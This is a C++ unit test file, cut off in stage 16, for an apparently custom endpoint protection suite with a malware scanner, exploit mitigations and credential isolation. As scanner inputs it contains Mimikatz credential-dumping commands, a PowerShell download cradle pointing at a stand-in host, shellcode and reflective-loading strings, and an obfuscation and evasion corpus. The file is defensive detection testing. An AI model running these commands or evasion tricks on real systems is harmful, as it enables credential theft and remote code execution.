// ============================================================================
// Sentinel Security System Unit Test Suite
// (tests/test_sentinel.cpp)
// ============================================================================

#include "sentinel.hpp"
#include <iostream>
#include <cassert>
#include <cstdint>
#include <cstring>
#include <atomic>
#include <random>
#include <thread>
#include <vector>

using namespace sentinel;

#define TEST_ASSERT(cond, msg) \
    do { \
        if (!(cond)) { \
            std::cerr << "[-] ASSERTION FAILED: " << msg << " (" << __FILE__ << ":" << __LINE__ << ")\n"; \
            return 1; \
        } \
    } while(0)

int main() {
    std::cout << "========================================================================\n"
              << "      Sentinel Security System & Endpoint Protection Test Suite         \n"
              << "========================================================================\n";

    // 1. SentinelCenter Product Registration & Health
    std::cout << "[Stage 1] Testing SentinelCenter Security Product Registration...\n";
    {
        auto& scm = SentinelCenterManager::get();
        SecurityProduct customAntivirus;
        customAntivirus.guid = "{11223344-5566-7788-99AA-BBCCDDEEFF00}";
        customAntivirus.displayName = "Enterprise Endpoint Defense";
        customAntivirus.pathToSignedProductExe = "C:\\Tools\\edr.exe";
        customAntivirus.providerType = SecurityProvider::Antivirus;
        customAntivirus.state = ProductState::On;
        customAntivirus.signatureStatus = SignatureStatus::UpToDate;
        
        TEST_ASSERT(scm.registerProduct(customAntivirus), "Must register custom product");
        auto prods = scm.getProducts(SecurityProvider::Antivirus);
        TEST_ASSERT(prods.size() >= 2, "Must contain at least default AegisDefender and custom product");
        TEST_ASSERT(scm.unregisterProduct(customAntivirus.guid), "Must unregister cleanly");
        std::cout << "  [PASS] SentinelCenter product registration lifecycle verified.\n";
    }

    // 2. SentinelScan Clean Content
    std::cout << "[Stage 2] Scanning Benign In-Memory Buffer...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        std::string safeScript = "function Test-Connection { return $true; }";
        ThreatDetection det;
        AmsiResult res = amsi.scanBuffer(safeScript.data(), safeScript.size(), "test.ps1", &det);
        TEST_ASSERT(res == AmsiResult::Clean, "Benign script must be clean");
        std::cout << "  [PASS] Clean content verified with zero false positives.\n";
    }

    // 3. EICAR Standard Antivirus Detection
    std::cout << "[Stage 3] Intercepting EICAR Standard Antivirus Test String...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        std::string eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        ThreatDetection det;
        AmsiResult res = amsi.scanString(eicar, "eicar.com", &det);
        TEST_ASSERT(AmsiResultIsMalware(res), "EICAR string must be flagged as malware");
        TEST_ASSERT(det.threatName == "Virus:DOS/EICAR_Test_File", "Threat name must identify EICAR");
        std::cout << "  [PASS] EICAR standard test signature intercepted cleanly.\n";
    }

    // 4. In-Memory Exploit & HackTool Detection
    std::cout << "[Stage 4] Intercepting Memory Credential Dumper (Mimikatz)...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        std::string payload = "powershell.exe -ep bypass -c \"sekurlsa::logonpasswords\"";
        ThreatDetection det;
        AmsiResult res = amsi.scanString(payload, "attack.ps1", &det);
        TEST_ASSERT(AmsiResultIsMalware(res), "Mimikatz payload must be detected");
        TEST_ASSERT(det.severityLevel == 5, "Severity level must be critical");
        std::cout << "  [PASS] In-memory credential dumper intercepted with critical severity.\n";
    }

    // 5. Exploit Guard Mitigation Activation
    std::cout << "[Stage 5] Enforcing Exploit Guard Process Mitigations...\n";
    {
        auto& guard = SentinelGuardManager::get();
        TEST_ASSERT(guard.isPolicyEnabled(MitigationPolicy::DEP), "DEP must be enabled");
        TEST_ASSERT(guard.isPolicyEnabled(MitigationPolicy::ASLR), "ASLR must be enabled");
        TEST_ASSERT(guard.isPolicyEnabled(MitigationPolicy::ControlFlowGuard), "CFG must be enabled");
        
        guard.enablePolicy(MitigationPolicy::ArbitraryCodeGuard);
        TEST_ASSERT(guard.isPolicyEnabled(MitigationPolicy::ArbitraryCodeGuard), "ACG must be enabled");
        
        // Test exploit block simulation
        uint64_t blocksBefore = guard.getTotalBlocks();
        bool allowed = guard.testMitigation(MitigationPolicy::ArbitraryCodeGuard, true);
        TEST_ASSERT(!allowed, "Exploit violation attempt must be blocked");
        TEST_ASSERT(guard.getTotalBlocks() == blocksBefore + 1, "Block counter incremented");
        std::cout << "  [PASS] Process mitigation policy successfully neutralized exploit attempt.\n";
    }

    // 6. Credential Guard IUM Enclave Isolation
    std::cout << "[Stage 6] Testing Credential Guard IUM Memory Shielding...\n";
    {
        auto& cg = SentinelCredGuardManager::get();
        TEST_ASSERT(cg.isVsmActive(), "Virtual Secure Mode must be active");
        TEST_ASSERT(cg.isLsaIsolated(), "LSA must be in isolated trustlet enclave");
        
        std::string failReason;
        bool dumpAllowed = cg.simulateMemoryDumpAttempt(512, failReason);
        TEST_ASSERT(!dumpAllowed, "Unauthorized LSASS memory dump must be denied");
        TEST_ASSERT(failReason.find("ACCESS_DENIED") != std::string::npos, "Reason must indicate ACCESS_DENIED");
        std::cout << "  [PASS] LSASS memory dump attempt successfully shielded by IUM enclave.\n";
    }

    // 7. Win32 C ABI Exports
    std::cout << "[Stage 7] Verifying Clean-Room Win32 C ABI Exports...\n";
    {
        void* ctx = nullptr;
        TEST_ASSERT(AmsiInitialize(L"TestApp", &ctx) == S_OK, "AmsiInitialize");
        TEST_ASSERT(ctx != nullptr, "Context pointer valid");

        uint32_t scanResult = 0;
        const char* safeStr = "Safe test data";
        TEST_ASSERT(AmsiScanBuffer(ctx, safeStr, 14, L"safe.dat", nullptr, &scanResult) == S_OK, "AmsiScanBuffer");
        TEST_ASSERT(scanResult == static_cast<uint32_t>(AmsiResult::Clean), "Buffer result clean");

        AmsiUninitialize(ctx);
        std::cout << "  [PASS] Win32 C ABI AMSI exports verified.\n";
    }

    // 8. SentinelCenter Hardening & Live WSC Health Evaluation
    std::cout << "[Stage 8] Testing SentinelCenter Validation, Bitmask Queries & WSC Health...\n";
    {
        auto& scm = SentinelCenterManager::get();

        // Empty GUID must be rejected
        SecurityProduct invalidProd;
        invalidProd.guid = "";
        invalidProd.displayName = "Invalid";
        TEST_ASSERT(!scm.registerProduct(invalidProd), "Empty GUID registration must fail");
        TEST_ASSERT(!scm.unregisterProduct(""), "Empty GUID unregistration must fail");

        // Bitmask filtering: None returns empty, Antivirus returns AV, Firewall returns FW
        TEST_ASSERT(scm.getProducts(SecurityProvider::None).empty(), "None provider filter returns empty");
        TEST_ASSERT(!scm.getProducts(SecurityProvider::Antivirus).empty(), "Antivirus filter returns default AV");
        TEST_ASSERT(!scm.getProducts(SecurityProvider::Firewall).empty(), "Firewall filter returns default FW");

        // Live WSC health query
        uint32_t health = 99;
        TEST_ASSERT(WscGetSecurityProviderHealth(static_cast<uint32_t>(SecurityProvider::All), &health) == S_OK, "WSC query S_OK");
        TEST_ASSERT(health == 0, "Default WSC health must be GOOD (0)");
        TEST_ASSERT(WscGetSecurityProviderHealth(0, &health) == E_INVALIDARG, "Zero provider mask returns E_INVALIDARG");
        TEST_ASSERT(WscGetSecurityProviderHealth(static_cast<uint32_t>(SecurityProvider::All), nullptr) == E_POINTER, "Null pHealth returns E_POINTER");

        // Simulate AV snoozed and disabled transitions, then restore
        const auto origAvs = scm.getProducts(SecurityProvider::Antivirus);
        TEST_ASSERT(!origAvs.empty(), "Default AV present");
        SecurityProduct avBackup = origAvs.front();

        SecurityProduct snoozedAv = avBackup;
        snoozedAv.state = ProductState::Snoozed;
        scm.registerProduct(snoozedAv);
        TEST_ASSERT(WscGetSecurityProviderHealth(static_cast<uint32_t>(SecurityProvider::Antivirus), &health) == S_OK, "WSC snooze query");
        TEST_ASSERT(health == 3, "Snoozed AV must report SNOOZE (3)");

        SecurityProduct offAv = avBackup;
        offAv.state = ProductState::Off;
        scm.registerProduct(offAv);
        TEST_ASSERT(WscGetSecurityProviderHealth(static_cast<uint32_t>(SecurityProvider::Antivirus), &health) == S_OK, "WSC poor query");
        TEST_ASSERT(health == 2, "Disabled AV must report POOR (2)");

        // Restore original AV
        scm.registerProduct(avBackup);
        TEST_ASSERT(WscGetSecurityProviderHealth(static_cast<uint32_t>(SecurityProvider::Antivirus), &health) == S_OK && health == 0,
                    "Restored AV reports GOOD (0)");
        std::cout << "  [PASS] SentinelCenter validation and live WSC health transitions verified.\n";
    }

    // 9. SentinelScan Hardening: Stale Detection Reset, UTF-16LE Detection, All Signatures & Admin Policy
    std::cout << "[Stage 9] Testing SentinelScan UTF-16LE, Stale Reset, Signatures & Admin Policy...\n";
    {
        auto& amsi = SentinelScanEngine::get();

        // Stale ThreatDetection must be cleared on subsequent clean scan
        ThreatDetection det;
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanString("Invoke-Mimikatz", "a.ps1", &det)), "Mimikatz detected");
        TEST_ASSERT(!det.threatName.empty(), "Detection populated");
        TEST_ASSERT(amsi.scanString("Write-Output 'clean'", "b.ps1", &det) == AmsiResult::Clean, "Clean script");
        TEST_ASSERT(det.threatName.empty() && det.signatureMatched.empty(), "Stale ThreatDetection cleared on clean scan");

        // Null / zero-length buffer safely returns Clean and resets detection
        det.threatName = "Stale";
        TEST_ASSERT(amsi.scanBuffer(nullptr, 10, "null", &det) == AmsiResult::Clean, "Null buffer clean");
        TEST_ASSERT(det.threatName.empty(), "Detection cleared on null buffer");

        // UTF-16LE encoded PowerShell payload must NOT bypass AMSI scanBuffer
        const std::string asciiMalware = "Invoke-Mimikatz -DumpCreds";
        std::vector<uint8_t> utf16le;
        utf16le.reserve(asciiMalware.size() * 2);
        for (char c : asciiMalware) {
            utf16le.push_back(static_cast<uint8_t>(c));
            utf16le.push_back(0x00);
        }
        AmsiResult u16Res = amsi.scanBuffer(utf16le.data(), utf16le.size(), "ps_utf16.ps1", &det);
        TEST_ASSERT(AmsiResultIsMalware(u16Res), "UTF-16LE encoded Mimikatz must be detected");

        // Remaining built-in exploit signatures
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanString("VirtualAlloc(0,0x1000,0x3000,0x40)", "shell.c", &det)), "Shellcode VirtualAlloc detected");
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanString("[System.Reflection.Assembly]::Load([Convert]::FromBase64String('AA=='))", "drop.ps1", &det)), "ReflectiveAssemblyLoad detected");
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanString("IEX (New-Object Net.WebClient).DownloadString('http://bad.example/p.ps1')", "cradle.ps1", &det)), "WebCradleDownload detected");

        // Admin-blocked policy patterns (empty pattern rejected)
        TEST_ASSERT(!amsi.addAdminBlockedPattern(""), "Empty admin policy pattern must be rejected");
        TEST_ASSERT(amsi.addAdminBlockedPattern("Remove-Item -Recurse -Force"), "Valid admin policy pattern added");
        AmsiResult blockedRes = amsi.scanString("remove-item -recurse -force C:\\Temp", "admin.ps1", &det);
        TEST_ASSERT(AmsiResultIsBlockedByAdmin(blockedRes), "Admin-blocked script intercepted case-insensitively");
        TEST_ASSERT(!AmsiResultIsMalware(blockedRes), "Admin-blocked result is distinct from malware");
        amsi.clearAdminBlockedPatterns();
        TEST_ASSERT(amsi.scanString("remove-item -recurse -force C:\\Temp", "admin.ps1", &det) == AmsiResult::Clean,
                    "Cleared admin policy no longer blocks");
        std::cout << "  [PASS] SentinelScan UTF-16LE, stale reset, signatures & admin policy verified.\n";
    }

    // 10. Win32 C ABI Edge Cases & Unicode Wide-String Safety
    std::cout << "[Stage 10] Verifying Win32 C ABI Error Handling & Wide-String UTF-8 Safety...\n";
    {
        void* ctx = nullptr;
        void* sess = nullptr;
        uint32_t res = 0;

        TEST_ASSERT(AmsiInitialize(L"App", nullptr) == E_POINTER, "AmsiInitialize rejects null context");
        TEST_ASSERT(AmsiInitialize(nullptr, &ctx) == E_INVALIDARG, "AmsiInitialize rejects null appName");
        TEST_ASSERT(AmsiInitialize(L"", &ctx) == E_INVALIDARG, "AmsiInitialize rejects empty appName");
        TEST_ASSERT(AmsiInitialize(L"SentinelTest", &ctx) == S_OK && ctx != nullptr, "AmsiInitialize succeeds");

        TEST_ASSERT(AmsiOpenSession(nullptr, &sess) == E_POINTER, "AmsiOpenSession rejects null ctx");
        TEST_ASSERT(AmsiOpenSession(ctx, nullptr) == E_POINTER, "AmsiOpenSession rejects null session");
        TEST_ASSERT(AmsiOpenSession(ctx, &sess) == S_OK && sess != nullptr, "AmsiOpenSession succeeds");

        const char* data = "clean";
        TEST_ASSERT(AmsiScanBuffer(nullptr, data, 5, L"x", sess, &res) == E_INVALIDARG, "AmsiScanBuffer rejects null ctx");
        TEST_ASSERT(AmsiScanBuffer(ctx, nullptr, 5, L"x", sess, &res) == E_INVALIDARG, "AmsiScanBuffer rejects null buf");
        TEST_ASSERT(AmsiScanBuffer(ctx, data, 5, L"x", sess, nullptr) == E_INVALIDARG, "AmsiScanBuffer rejects null result");

        TEST_ASSERT(AmsiScanString(nullptr, L"clean", L"x", sess, &res) == E_INVALIDARG, "AmsiScanString rejects null ctx");
        TEST_ASSERT(AmsiScanString(ctx, nullptr, L"x", sess, &res) == E_INVALIDARG, "AmsiScanString rejects null string");
        TEST_ASSERT(AmsiScanString(ctx, L"clean", L"x", sess, nullptr) == E_INVALIDARG, "AmsiScanString rejects null result");

        // Regression: high-byte wchar_t (e.g. U+0169 'ĩ' whose low byte is 'i') must NOT collide with ASCII "invoke-mimikatz"
        const wchar_t nonAsciiWide[] = { 0x0169, L'n', L'v', L'o', L'k', L'e', L'-', L'm', L'i', L'm', L'i', L'k', L'a', L't', L'z', 0 };
        TEST_ASSERT(AmsiScanString(ctx, nonAsciiWide, L"unicode.ps1", sess, &res) == S_OK, "Unicode AmsiScanString S_OK");
        TEST_ASSERT(res == static_cast<uint32_t>(AmsiResult::Clean), "High-byte wchar_t must not truncate to ASCII");

        // Genuine wide malware string must be caught
        TEST_ASSERT(AmsiScanString(ctx, L"Invoke-Mimikatz -DumpCreds", L"evil.ps1", sess, &res) == S_OK, "Malware AmsiScanString S_OK");
        TEST_ASSERT(AmsiResultIsMalware(static_cast<AmsiResult>(res)), "Wide malware string detected");

        AmsiCloseSession(ctx, sess);
        AmsiUninitialize(ctx);
        std::cout << "  [PASS] Win32 C ABI error contracts & UTF-8 wide-string safety verified.\n";
    }

    // 11. Exploit Guard Policy Toggle & Enforcement
    std::cout << "[Stage 11] Testing Exploit Guard Toggle Lifecycle & All Mitigations...\n";
    {
        auto& guard = SentinelGuardManager::get();
        guard.disablePolicy(MitigationPolicy::ChildProcessPolicy);
        TEST_ASSERT(!guard.isPolicyEnabled(MitigationPolicy::ChildProcessPolicy), "ChildProcessPolicy disabled");

        const uint64_t before = guard.getTotalBlocks();
        TEST_ASSERT(guard.testMitigation(MitigationPolicy::ChildProcessPolicy, true), "Disabled policy allows operation");
        TEST_ASSERT(guard.getTotalBlocks() == before, "Disabled policy does not increment block counter");

        guard.enablePolicy(MitigationPolicy::ChildProcessPolicy);
        TEST_ASSERT(guard.testMitigation(MitigationPolicy::ChildProcessPolicy, false), "Non-violation passes even when enabled");
        TEST_ASSERT(!guard.testMitigation(MitigationPolicy::ChildProcessPolicy, true), "Enabled policy blocks violation");
        TEST_ASSERT(guard.getTotalBlocks() == before + 1, "Enabled policy increments block counter");
        TEST_ASSERT(std::string(MitigationPolicyToString(MitigationPolicy::StrictHandleCheck)).find("Handle") != std::string::npos,
                    "MitigationPolicyToString covers StrictHandleCheck");
        std::cout << "  [PASS] Exploit Guard toggle & enforcement verified.\n";
    }

    // 12. Master Security Posture Report
    std::cout << "[Stage 12] Verifying Unified SentinelSecuritySystem Status Report...\n";
    {
        const std::string report = SentinelSecuritySystem::get().getFullStatusReport();
        TEST_ASSERT(report.find("SentinelCenter") != std::string::npos, "Report includes SentinelCenter");
        TEST_ASSERT(report.find("SentinelScan") != std::string::npos, "Report includes SentinelScan");
        TEST_ASSERT(report.find("SentinelGuard") != std::string::npos, "Report includes SentinelGuard");
        TEST_ASSERT(report.find("SentinelCredGuard") != std::string::npos, "Report includes SentinelCredGuard");
        std::cout << "  [PASS] Unified master status report verified.\n";
    }

    // 13. Multi-Threaded Concurrency Stress (ASan/UBSan Thread-Safety Verification)
    std::cout << "[Stage 13] Running Multi-Threaded Concurrency Stress Across Subsystems...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        auto& guard = SentinelGuardManager::get();
        auto& cg = SentinelCredGuardManager::get();
        auto& scm = SentinelCenterManager::get();

        const uint64_t scansBefore = amsi.getTotalScans();
        const uint64_t blocksBefore = guard.getTotalBlocks();
        const uint64_t dumpsBefore = cg.getBlockedDumps();

        constexpr int kThreads = 4;
        constexpr int kIters = 50;
        std::vector<std::thread> workers;
        workers.reserve(kThreads);
        for (int t = 0; t < kThreads; ++t) {
            workers.emplace_back([&, t]() {
                for (int i = 0; i < kIters; ++i) {
                    ThreatDetection localDet;
                    if ((i + t) % 2 == 0) {
                        amsi.scanString("Write-Host 'safe'", "t.ps1", &localDet);
                    } else {
                        amsi.scanString("sekurlsa::logonpasswords", "bad.ps1", &localDet);
                    }
                    guard.testMitigation(MitigationPolicy::DEP, true);
                    std::string reason;
                    cg.simulateMemoryDumpAttempt(static_cast<uint32_t>(1000 + t), reason);
                    (void)scm.getHealthSummary();
                    (void)guard.getActivePoliciesBitmask();
                }
            });
        }
        for (auto& w : workers) w.join();

        TEST_ASSERT(amsi.getTotalScans() >= scansBefore + static_cast<uint64_t>(kThreads * kIters), "Concurrent scans accounted");
        TEST_ASSERT(guard.getTotalBlocks() >= blocksBefore + static_cast<uint64_t>(kThreads * kIters), "Concurrent guard blocks accounted");
        TEST_ASSERT(cg.getBlockedDumps() >= dumpsBefore + static_cast<uint64_t>(kThreads * kIters), "Concurrent dump blocks accounted");
        std::cout << "  [PASS] Multi-threaded concurrency stress passed cleanly.\n";
    }

    // 14. PowerShell Obfuscation / Evasion Corpus & Unicode Surrogate Safety
    std::cout << "[Stage 14] Verifying PowerShell Obfuscation/Evasion Corpus & UTF-16/Unicode Hardening...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        ThreatDetection det;

        auto toUtf16 = [](std::string_view ascii, bool bigEndian, bool withBom, bool appendNonAscii) {
            std::vector<uint8_t> out;
            if (withBom) {
                out.push_back(bigEndian ? 0xFEu : 0xFFu);
                out.push_back(bigEndian ? 0xFFu : 0xFEu);
            }
            if (appendNonAscii) {
                // U+2014 em-dash comment prefix to verify non-ASCII BMP chars don't defeat UTF-16 scan
                uint16_t emDash = 0x2014u;
                out.push_back(bigEndian ? static_cast<uint8_t>(emDash >> 8) : static_cast<uint8_t>(emDash & 0xFFu));
                out.push_back(bigEndian ? static_cast<uint8_t>(emDash & 0xFFu) : static_cast<uint8_t>(emDash >> 8));
            }
            for (char c : ascii) {
                uint8_t b = static_cast<uint8_t>(c);
                if (bigEndian) {
                    out.push_back(0x00u);
                    out.push_back(b);
                } else {
                    out.push_back(b);
                    out.push_back(0x00u);
                }
            }
            return out;
        };

        auto base64Encode = [](const uint8_t* data, size_t len) {
            static constexpr char kTab[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            std::string out;
            out.reserve(((len + 2) / 3) * 4);
            for (size_t i = 0; i < len; i += 3) {
                uint32_t v = static_cast<uint32_t>(data[i]) << 16;
                if (i + 1 < len) v |= static_cast<uint32_t>(data[i + 1]) << 8;
                if (i + 2 < len) v |= static_cast<uint32_t>(data[i + 2]);
                out.push_back(kTab[(v >> 18) & 0x3Fu]);
                out.push_back(kTab[(v >> 12) & 0x3Fu]);
                out.push_back((i + 1 < len) ? kTab[(v >> 6) & 0x3Fu] : '=');
                out.push_back((i + 2 < len) ? kTab[v & 0x3Fu] : '=');
            }
            return out;
        };

        // Synthetic obfuscation/evasion corpus covering backticks, carets, concatenation, quotes, whitespace, zero-width, NULs
        const std::vector<std::string> obfuscatedVectors = {
            "In`vo`ke-Mi`mi`katz -DumpCreds",
            "I^n^v^o^k^e-Mimikatz",
            "$a = 'Invoke-' + 'Mimikatz'",
            "$b = \"sekur\" + \"lsa::logonpasswords\"",
            "VirtualAlloc( 0 , 0x1000 , 0x3000 , 0x40 )",
            "(New-Object Net.WebClient).DownloadString(\"http://test.invalid/sample.ps1\")",
            std::string("Invoke-\xE2\x80\x8B") + "Mimikatz", // U+200B zero-width space
            std::string("sekurlsa::", 10) + std::string(1, '\0') + "logonpasswords", // Embedded NUL
            std::string("\xEF\xBB\xBF") + "In`vo`ke-Mi`mi`katz" // UTF-8 BOM + backticks
        };
        for (size_t idx = 0; idx < obfuscatedVectors.size(); ++idx) {
            AmsiResult r = amsi.scanBuffer(obfuscatedVectors[idx].data(), obfuscatedVectors[idx].size(), "evasion.ps1", &det);
            TEST_ASSERT(AmsiResultIsMalware(r), "Obfuscated vector #" + std::to_string(idx) + " must be detected");
            TEST_ASSERT(!det.threatName.empty(), "Detection metadata must be populated");
        }

        // UTF-16LE with BOM + non-ASCII Unicode char + odd trailing byte
        auto u16LeBom = toUtf16("In`vo`ke-Mi`mi`katz", false, true, true);
        u16LeBom.push_back(0x7Au); // odd trailing byte
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanBuffer(u16LeBom.data(), u16LeBom.size(), "bom_le.ps1", &det)),
                    "UTF-16LE BOM + non-ASCII + odd tail must be detected");

        // UTF-16BE with BOM
        auto u16BeBom = toUtf16("sekurlsa::logonpasswords", true, true, false);
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanBuffer(u16BeBom.data(), u16BeBom.size(), "bom_be.ps1", &det)),
                    "UTF-16BE BOM payload must be detected");

        // UTF-16LE BOM-less with non-ASCII character mixed in
        auto u16LeUnicode = toUtf16("Invoke-Mimikatz", false, false, true);
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanBuffer(u16LeUnicode.data(), u16LeUnicode.size(), "u16_uni.ps1", &det)),
                    "UTF-16LE payload with non-ASCII prefix must be detected");

        // PowerShell -EncodedCommand style Base64 (both UTF-8 and UTF-16LE encoded synthetic test tokens)
        const std::string rawToken = "Invoke-Mimikatz";
        const std::string b64Utf8 = "powershell.exe -enc " + base64Encode(reinterpret_cast<const uint8_t*>(rawToken.data()), rawToken.size());
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanString(b64Utf8, "b64_utf8.ps1", &det)),
                    "Base64 UTF-8 payload must be detected");

        auto rawU16 = toUtf16("Invoke-Mimikatz", false, false, false);
        const std::string b64Utf16 = "powershell.exe -EncodedCommand " + base64Encode(rawU16.data(), rawU16.size());
        TEST_ASSERT(AmsiResultIsMalware(amsi.scanString(b64Utf16, "b64_utf16.ps1", &det)),
                    "Base64 UTF-16LE payload must be detected");

        // Benign Base64 & Unicode strings must remain Clean (zero false positives)
        const std::string benignMsg = "Write-Host 'MicaNT clean telemetry-free script'";
        const std::string b64Benign = "powershell.exe -enc " + base64Encode(reinterpret_cast<const uint8_t*>(benignMsg.data()), benignMsg.size());
        TEST_ASSERT(amsi.scanString(b64Benign, "benign_b64.ps1", &det) == AmsiResult::Clean,
                    "Benign Base64 script must remain Clean");

        // Wide-string surrogate pair & lone surrogate safety
        if constexpr (sizeof(wchar_t) == 2) {
            const wchar_t validPair[] = { static_cast<wchar_t>(0xD83Du), static_cast<wchar_t>(0xDE80u), 0 }; // U+1F680
            const std::string utf8Pair = wideToUtf8(validPair);
            TEST_ASSERT(utf8Pair == "\xF0\x9F\x9A\x80", "UTF-16 surrogate pair must encode to valid 4-byte UTF-8");
            const wchar_t loneHigh[] = { static_cast<wchar_t>(0xD800u), L'A', 0 };
            const std::string utf8Lone = wideToUtf8(loneHigh);
            TEST_ASSERT(utf8Lone == "\xEF\xBF\xBD" "A", "Unpaired high surrogate must map to U+FFFD");
        } else {
            const wchar_t loneSurr[] = { static_cast<wchar_t>(0xD800u), L'A', 0 };
            const std::string utf8Lone = wideToUtf8(loneSurr);
            TEST_ASSERT(utf8Lone == "\xEF\xBF\xBD" "A", "Invalid UTF-32 surrogate must map to U+FFFD");
        }

        std::cout << "  [PASS] PowerShell obfuscation corpus, UTF-16 BOM/Unicode & surrogate safety verified.\n";
    }

    // 15. Malformed PE & Binary Buffer Fuzz Verification Suite
    std::cout << "[Stage 15] Running Malformed PE & Binary Buffer Fuzz Verification (512+ buffers)...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        ThreatDetection det;

        // 15a. Edge sizes: 0, 1, 2, 3, 5, 7, odd sizes, all-0x00, all-0xFF, alternating 0x00/0xFF
        const uint8_t oneByte = 0x4Du;
        TEST_ASSERT(amsi.scanBuffer(&oneByte, 0, "zero.bin", &det) == AmsiResult::Clean, "0-byte buffer safe");
        TEST_ASSERT(amsi.scanBuffer(&oneByte, 1, "one.bin", &det) == AmsiResult::Clean, "1-byte buffer safe");

        std::vector<uint8_t> zeros(4096, 0x00u);
        std::vector<uint8_t> ones(4095, 0xFFu);
        std::vector<uint8_t> alt(2049);
        for (size_t i = 0; i < alt.size(); ++i) alt[i] = (i % 2 == 0) ? 0x00u : 0xFFu;
        TEST_ASSERT(amsi.scanBuffer(zeros.data(), zeros.size(), "zeros.bin", &det) == AmsiResult::Clean, "All-zero buffer clean");
        TEST_ASSERT(amsi.scanBuffer(ones.data(), ones.size(), "ones.bin", &det) == AmsiResult::Clean, "All-FF buffer clean");
        TEST_ASSERT(amsi.scanBuffer(alt.data(), alt.size(), "alt.bin", &det) == AmsiResult::Clean, "Alternating buffer clean");

        // 15b. Synthetic malformed PE headers (truncated DOS, wrapping e_lfanew = 0x7FFFFFFF / 0xFFFFFFFF, corrupt section table)
        const std::vector<std::vector<uint8_t>> malformedPEs = {
            { 'M', 'Z' },
            { 'M', 'Z', 0x90u, 0x00u, 0x03u, 0x00u }, // Truncated DOS header
            []() {
                std::vector<uint8_t> pe(64, 0x00u);
                pe[0] = 'M'; pe[1] = 'Z';
                // e_lfanew = 0xFFFFFFFF (wraps/OOB)
                pe[60] = 0xFFu; pe[61] = 0xFFu; pe[62] = 0xFFu; pe[63] = 0xFFu;
                return pe;
            }(),
            []() {
                std::vector<uint8_t> pe(128, 0xCCu);
                pe[0] = 'M'; pe[1] = 'Z';
                pe[60] = 64u; pe[61] = 0; pe[62] = 0; pe[63] = 0;
                pe[64] = 'P'; pe[65] = 'E'; pe[66] = 0; pe[67] = 0;
                // Bogus NumberOfSections = 0xFFFF
                pe[70] = 0xFFu; pe[71] = 0xFFu;
                return pe;
            }()
        };
        for (const auto& pe : malformedPEs) {
            TEST_ASSERT(amsi.scanBuffer(pe.data(), pe.size(), "malformed.exe", &det) == AmsiResult::Clean,
                        "Malformed benign PE must scan safely without crash/UB");
        }

        // 15c. Synthetic PE binary with embedded UTF-16LE wide string in .rdata at both even & odd offsets
        for (size_t offset : { size_t{128}, size_t{129} }) {
            std::vector<uint8_t> pe(512, 0x90u);
            pe[0] = 'M'; pe[1] = 'Z';
            pe[60] = 64u; pe[61] = 0; pe[62] = 0; pe[63] = 0;
            pe[64] = 'P'; pe[65] = 'E'; pe[66] = 0; pe[67] = 0;
            const std::string wideSig = "sekurlsa::logonpasswords";
            for (size_t i = 0; i < wideSig.size(); ++i) {
                pe[offset + i * 2] = static_cast<uint8_t>(wideSig[i]);
                pe[offset + i * 2 + 1] = 0x00u;
            }
            TEST_ASSERT(AmsiResultIsMalware(amsi.scanBuffer(pe.data(), pe.size(), "pe_wide.dll", &det)),
                        "Embedded UTF-16LE signature inside PE binary must be detected");
        }

        // 15d. Deterministic PRNG binary + malformed UTF-16 + adversarial Base64 fuzz corpus (512 buffers)
        std::mt19937 rng(0x5E471E1u);
        for (int iter = 0; iter < 512; ++iter) {
            const size_t len = static_cast<size_t>(rng() % 1024u) + 1u;
            std::vector<uint8_t> buf(len);
            if (iter % 4 == 0) {
                // Malformed UTF-16LE/BE with BOM and unpaired surrogates
                buf[0] = (iter % 8 == 0) ? 0xFFu : 0xFEu;
                if (len > 1) buf[1] = (iter % 8 == 0) ? 0xFEu : 0xFFu;
                for (size_t j = 2; j < len; ++j) {
                    buf[j] = (j % 4 == 3) ? 0xD8u : static_cast<uint8_t>(rng() & 0xFFu);
                }
            } else if (iter % 4 == 1) {
                // Adversarial Base64-alphabet spam with broken padding
                static constexpr char kB64[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=";
                for (size_t j = 0; j < len; ++j) {
                    buf[j] = static_cast<uint8_t>(kB64[rng() % (sizeof(kB64) - 1)]);
                }
            } else if (iter % 4 == 2) {
                // Synthetic malformed PE headers + random payload
                for (size_t j = 0; j < len; ++j) buf[j] = static_cast<uint8_t>(rng() & 0xFFu);
                if (len >= 2) { buf[0] = 'M'; buf[1] = 'Z'; }
            } else {
                // Pure random bytes
                for (size_t j = 0; j < len; ++j) buf[j] = static_cast<uint8_t>(rng() & 0xFFu);
            }
            (void)amsi.scanBuffer(buf.data(), buf.size(), "fuzz.bin", &det);
        }
        std::cout << "  [PASS] Malformed PE & 512-buffer deterministic binary fuzz suite passed cleanly.\n";
    }

    // 16. High-Contention Concurrency: AMSI + Admin Policy + Guard/CredGuard Policy Toggles + WSC Health
    std::cout << "[Stage 16] Running High-Contention Concurrency & Policy Toggle Verification...\n";
    {
        auto& amsi = SentinelScanEngine::get();
        auto& guard = SentinelGuardManager::get();
        auto& cg = SentinelCredGuardManager::get();
        auto& scm = SentinelCenterManager::get();

        // 16a. Verify WSC health severity precedence (POOR overrides SNOOZE, 0 returns NOTMONITORED)
        TEST_ASSERT(scm.evaluateProviderHealth(0) == 1u, "Zero mask evaluates to NOTMONITORED (1)");
        const auto avOrig = scm.getProducts(SecurityProvider::Antivirus).front();
        const auto fwOrig = scm.getProducts(SecurityProvider::Firewall).front();
        {
            SecurityProduct avSnooze = avOrig;
            avSnooze.state = ProductState::Snoozed;
            SecurityProduct fwOff = fwOrig;
            fwOff.state = ProductState::Off;
            scm.registerProduct(avSnooze);
